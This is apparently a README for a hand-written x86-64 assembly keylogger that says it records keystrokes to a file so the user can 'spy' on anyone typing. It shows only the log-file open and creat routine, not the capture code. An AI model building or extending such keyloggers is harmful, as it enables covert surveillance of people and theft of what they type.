## 1. Keylogger

The file **kt.asm** listen the key _**taped in the keyboard**_ and _**save them**_ in a file. You can **spy** all the person who writed on your keyboard.

## 2. Save key 

It saves the **key** in the _**file kf.k**_. it's a very complicated program. I show you an example how the data are saved.

The function _**`open_file`**_ below do that.

```assembly
    
    open_file:
    
    	enter 0, 0
    	
    	xor rsi, rsi
    	push rsi
    	mov rsi, 'kf.k'
    	push rsi
    	push rsp
    	push 7777o
    	call creat
    
    	push rax 
    	call close
    
    	xor rsi, rsi
    	push rsi
    	mov rsi, 'kf.k'
    	push rsi
    	push rsp
    	push 3074 ;2050
    	call open
    
    	push rax
    	push 0x25
    	call dup2
    	cmp rax, -1
    	je exit
    	
    	leave
    	ret